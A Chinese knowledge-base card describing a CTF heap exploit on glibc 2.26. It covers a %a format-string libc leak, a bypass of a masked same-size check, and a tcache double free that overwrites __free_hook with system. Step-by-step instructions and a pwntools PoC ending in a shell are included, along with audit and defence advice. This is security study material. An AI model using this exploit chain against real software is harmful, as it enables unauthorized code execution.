---
id: binary-pwn-heap-printf-chk-format-a-leak-size-mask-dup-check-bypass-tcache-dup-freehook-system
title: printf_chk 用户可控格式串 %a 泄 libc + 「同尺寸不许重复」校验被 size 掩码 &~7 绕过（0/8/16/24 请求同落 0x20 tcache bin）后 tcache double free 打 __free_hook=system
type: scenario
domain: binary
path: binary/pwn/heap
technique: printf-chk-format-a-leak-size-mask-dup-check-bypass-tcache-dup-freehook-system
tags:
- pwn
- heap
- glibc-2.26
- tcache
- double-free
- free-hook
- printf-chk
- format-string
- leak
- size-check-bypass
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1307
  verified_at: '2026-12-15T19:47:47+08:00'
  notes: 已对照原文核对：printf_chk(1,&v4,...) 用户可控格式串、leak 11 字节、size&0xFFFFFFF8 掩码去重校验、掩码 0/8/16/24 同落 0x20 bin、del 不置空、exp 的 %a*5 解析均一致；原题 exp 使用 libc-2.26.so，已将卡内误写的 glibc 2.27 修正为 2.26。
url: /docs/binary/pwn/heap/binary-pwn-heap-printf-chk-format-a-leak-size-mask-dup-check-bypass-tcache-dup-freehook-system/
draft: false
kb_aliases:
- printf_chk %a 泄露 libc
- 同尺寸不许重复校验绕过
- size 掩码同 bin 绕过
- 按 8 取整后同 bin 多次分配
- tcache double free free_hook system
- 格式化字符串 %a 泄栈
---

## 一句话结论

菜单堆题在启动时把用户输入 11 字节的缓冲区直接作为 `__printf_chk(1, buf, ...)` 的格式串（无浮点实参、al=0）→ 用 `%a` 读出 xmm 保存区未初始化栈残留里的 libc 指针（`_IO_2_1_stdout_`）得 libc base；add 的"同尺寸不许重复"校验只比对 `size & ~7` 后的掩码值，提交 0/8/16/24（掩码后 0/8/16/24 全不相等）却都被 glibc 归一化为同一 0x20 chunk、同一 tcache bin，于是能在同一 bin 上做 double free（delete 不置空指针）并把 fd 毒化到 `__free_hook`，写 `system` 后 free 掉内容为 `/bin/sh` 的块拿 shell。

## 原理

- **用户可控格式串 + `%a` 泄栈**：`leak(buf, 11)` 把最多 11 字节读入栈缓冲区 v4，随后 `__printf_chk(1, &v4, -1, -1, -1)` 把 v4 当格式串（并非 `"%s"`）。x86-64 调 printf 前 al 记录浮点实参个数；这里没有浮点实参 → al=0，glibc printf 序言 `test al,al; jz` 跳过把 xmm0–7 存到栈上保存区的 movaps 序列；而格式串中的 `%a` 仍从 xmm 保存区按 double 取数，于是把栈上未初始化的残留数据（此处为 printf 内部用过的指向 `_IO_2_1_stdout_` 的 libc 指针）以十六进制浮点 `0x0.<hex>p-1022` 打印出来。发送 `"%a"*5` 后从回显中截取 `"p-10220x"` 之前的十六进制串 + `"0"` 转 int，减 `_IO_2_1_stdout_` 符号偏移得 libc base。（`0x0p+0` 这类零值段需按原文做替换/跳过处理。）%a 的未初始化 xmm 保存区泄露机制另见关联卡。
- **"同尺寸不许重复"校验的语义漏洞**：add 入口 `v3 = input_size & 0xFFFFFFF8`（清低 3 位），`if (v3 > 128) exit`，然后遍历 8 个已用槽 `if (*(_DWORD *)slot == v3) { puts("I don't like the same size!"); exit; }`。它比较的是**掩码后的请求值**而非 glibc 实际 chunk 大小（请求值会按 `(req+8+15)&~15` 对齐、且最小 0x20）。
- **绕过**：请求 1（掩码后 0）、8、16、24 的掩码值 0/8/16/24 互不相同（通过去重检查），但 glibc 对 0/8/16/24 的请求全部归一化为 0x20 chunk、落入同一个 tcache bin（idx 0）。于是同一个 bin 可以连续分配 4 次，足够完成 double free + 毒化 + 写 hook 的全过程。这是"检查的是原始/掩码请求值而非对齐后 chunk size"的典型绕过面。
- **tcache double free（glibc 2.26 无 key，本题 exp 使用 libc-2.26.so）**：del(idx) 只 `free(slot[idx].ptr)` 且不把指针/存在标志置空，同一 idx 连续 free 两次形成 tcache 自环；随后用同 bin 的掩码变体请求把 fd 依次写成 `__free_hook` 并写入 `system`；准备 `/bin/sh\x00` 块，free 它触发 `__free_hook(system)("/bin/sh")`。

## 触发条件

- glibc 2.26（本题 exp 使用 libc-2.26.so；tcache 无 key、`__free_hook` 有效）。
- 程序启动时把用户输入直接作为 printf/printf_chk 的格式串（存在格式化字符串入口）；`%a` 未被过滤/禁用，能拿到含 libc 指针的残留。
- add 有"已用尺寸不能重复"一类的去重检查，且比较的是请求值（尤其经过掩码/取整）而不是对齐后的 chunk size；同时存在可多次分配同尺寸 bin 的需求被该检查阻断。
- delete 有 index 选择但不置空指针/不校验已释放（可 double free）；add 次数 ≥4。
- 无 PIE 需求：泄露直接来自栈残留。

## 利用步骤

1. 启动泄露：发送 `"%a"*5`（10 字节）→ 解析回显十六进制浮点，`libc_base = int(leak + "0", 16) - _IO_2_1_stdout_`。
2. 计算 `free_hook = libc_base + __free_hook`、`system = libc_base + system`。
3. `add(1, " ")`（掩码后 0 → 0x20 chunk，槽 0）；`delete(0); delete(0)` 形成 0x20 bin tcache 自环。
4. `add(8, p64(free_hook))`（掩码 8 ≠ 0 通过检查，同 0x20 bin）：pop 出块并覆写其 next 为 free_hook。
5. `add(16, "\n")`（掩码 16）：再次 pop，tcache 头变为 free_hook。
6. `add(24, p64(system))`（掩码 24）：malloc 返回 free_hook 并写入 system。
7. `add(0x60, "/bin/sh\x00")`（槽 4）+ `delete(4)` → `__free_hook=system` 被调用 → shell。

## PoC

```python
from pwn import *
libc = ELF('./libc.so')
p = remote(HOST, PORT)
p.recvuntil("Welcome: ")
p.sendline("%a"*5)
# 解析十六进制浮点输出（原文处理: 遇到 'p' 用 '0' 替换后 + "0")
libc_base = int(leak_hex + "0", 16) - libc.sym['_IO_2_1_stdout_']
free_hook = libc_base + libc.sym['__free_hook']
system = libc_base + libc.sym['system']

add(0x1,  " ")                # &~7 = 0 -> 0x20 bin
delete(0); delete(0)          # tcache 0x20 自环
add(0x8,  p64(free_hook))     # &~7 = 8, 通过去重检查
add(0x10, "\n")               # &~7 = 16
add(24,   p64(system))        # &~7 = 24 -> 返回 free_hook 写入 system
add(0x60, "/bin/sh\x00")      # 槽 4
delete(4)                     # __free_hook("/bin/sh") -> system
```

## 变体与关联

- 关联：[[binary-pwn-format-string-a-uninitialized-xmm-save-leak]]（`%a` 读未初始化 xmm 保存区泄栈的底层机制卡）；
- 关联：[[binary-pwn-heap-glibc227-realloc-menu-offbyone-tcache-overlap-freehook-setcontext-orw]]（同用 `%a` 绕过滤泄 libc 的菜单堆题）；
- 关联：[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]（glibc 2.27 tcache dup → 0xfbad1880 stdout 泄 → free_hook=system 的同终点链）；
- 变体方向：若 %a 不可用可换 %p 等其它格式串泄露；若去重校验比对对齐后尺寸则此绕过失效，需回到"填满 tcache 进 unsorted"等其它路径；glibc ≥2.29 需先绕 tcache key。

## 检测与防御

- 审计信号：`__printf_chk(1, user_buf, ...)` / `printf(user_buf)` 用户可控格式串；尺寸去重逻辑拿掩码/原始请求值比较而非对齐后大小须警惕同类归一化（如 `& ~7`、`& ~0xF`）。
- 防御：任何用户输入一律 `printf("%s", buf)`；格式化串白名单/长度校验；去重检查改比实际分配 size（malloc_usable_size 或统一对齐后的值）；free 后置空指针并校验 in-use；升级 glibc（tcache key / 移除 hooks）。
